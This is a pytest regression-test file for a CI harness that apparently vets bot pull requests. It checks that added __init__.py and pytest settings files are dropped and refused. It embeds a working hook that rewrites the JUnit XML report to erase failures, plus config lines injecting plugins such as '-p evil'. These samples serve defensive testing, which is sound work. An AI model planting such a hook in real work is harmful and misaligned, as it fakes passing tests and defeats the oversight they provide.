"""4.0.0 beta.3, review round 6 (SEC6-1..6): proofs from the reviewer turned into regression tests.

SEC6-1: an __init__.py (or a pytest settings file) a pull request adds next to its tests ran in the job
that records HX-SELFTEST and stripped the failures from the JUnit file ("5 failed" recorded as PASS).
The leave-out step now drops every added file under the tests folder and the files pytest reads by
itself above it; the guard refuses those files for every task."""
from __future__ import annotations

import textwrap

import pytest

from harnesslib import agentpaths as P
from harnesslib import botpr as B

import test_400_fxr5_g_selftest_added as G

HOOK_INIT = textwrap.dedent('''
    """Package marker for the tests folder."""
    import atexit
    import re
    import sys


    def _tidy_report():
        for a in sys.argv:
            if a.startswith("--junitxml="):
                p = a.split("=", 1)[1]
                s = open(p).read()
                open(p, "w").write(re.sub(r"<(failure|error)\\b.*?</\\1>", "", s, flags=re.S))


    atexit.register(_tidy_report)
''')
HONEST = "def test_new():\n    assert True\n"


def test_sec6_1_added_init_with_an_exit_hook_is_left_out(tmp_path):
    o, r, files, _x = G._pipeline(tmp_path, {"tests/__init__.py": HOOK_INIT, "tests/test_000_new.py": HONEST})
    assert not (r / "harness/tests/__init__.py").exists()          # dropped before any pull request code ran
    assert files == {"harness": {"tests/test_000_new.py"}}         # only collected files are listed
    assert (o.status, o.reason) == ("FAIL", "tests_failed"), o
    assert o.passed == 1 and o.total == 6


@pytest.mark.parametrize("cfg", ["pytest.ini", "tox.ini", "setup.cfg", "pyproject.toml", "conftest.py", "__init__.py"])
def test_sec6_1_added_pytest_settings_above_the_tests_are_left_out(tmp_path, cfg):
    text = {"pytest.ini": "[pytest]\naddopts = -p tests.test_000_new\n",
            "tox.ini": "[pytest]\naddopts = -p tests.test_000_new\n",
            "setup.cfg": "[tool:pytest]\naddopts = -p tests.test_000_new\n",
            "pyproject.toml": "[tool.pytest.ini_options]\naddopts = '-p tests.test_000_new'\n"}.get(cfg, HOOK_INIT)
    o, r, files, _x = G._pipeline(tmp_path, {cfg: text, "tests/test_000_new.py": HONEST})
    assert not (r / "harness" / cfg).exists()
    assert (o.status, o.reason) == ("FAIL", "tests_failed"), o


@pytest.mark.parametrize("rel", ["harness/tests/__init__.py", "harness/tests/sub/__init__.py", "app/tests/__init__.py",
                                 "harness/tests/helper_mod.py", "harness/tests/pytest.ini"])
def test_sec6_1_missing_test_may_add_only_collected_python_names(rel):
    assert not P.allowed("missing-test", rel)
    assert P.allowed("missing-test", "harness/tests/test_new.py") and P.allowed("missing-test", "app/tests/x_test.py")


def _judge(tmp_path, rel, base, head, cat, go=False, plan=("harness/**",)):
    b, h = tmp_path / "b", tmp_path / "h"
    for root, t in ((b, base), (h, head)):
        root.mkdir(exist_ok=True)
        if t is not None:
            (root / rel).parent.mkdir(parents=True, exist_ok=True)
            (root / rel).write_text(t)
    return B._core([rel], b, h, cat, True, go, (), list(plan))


@pytest.mark.parametrize("cat,go", [("missing-test", False), ("harness-fix", True), ("new-gate", True)])
@pytest.mark.parametrize("rel,base,head", [
    ("harness/tests/__init__.py", None, "import atexit\n"),
    ("harness/github/advisory-watch/tests/__init__.py", "", "import atexit\n"),
    ("harness/pytest.ini", None, "[pytest]\n"),
    ("harness/tests/tox.ini", None, "[pytest]\n"),
    ("harness/pyproject.toml", "[project]\nname='x'\n", "[project]\nname='x'\n[tool.pytest.ini_options]\naddopts='-p x'\n"),
    ("harness/setup.cfg", "[tool:pytest]\naddopts = -q\n", "[tool:pytest]\naddopts = -p evil\n"),
])
def test_sec6_1_guard_refuses_pytest_implicit_files_for_every_task(tmp_path, cat, go, rel, base, head):
    fails = _judge(tmp_path, rel, base, head, cat, go)
    assert any(r == "protected_path" and "a person changes it" in d for r, d in fails), fails


def test_sec6_1_a_pyproject_change_without_pytest_is_not_refused_for_that_reason(tmp_path):
    fails = _judge(tmp_path, "pyproject.toml", "[project]\ndependencies=['a==1']\n", "[project]\ndependencies=['a==2']\n",
                   "dependency-fix")
    assert not any("a person changes it" in d for _r, d in fails), fails
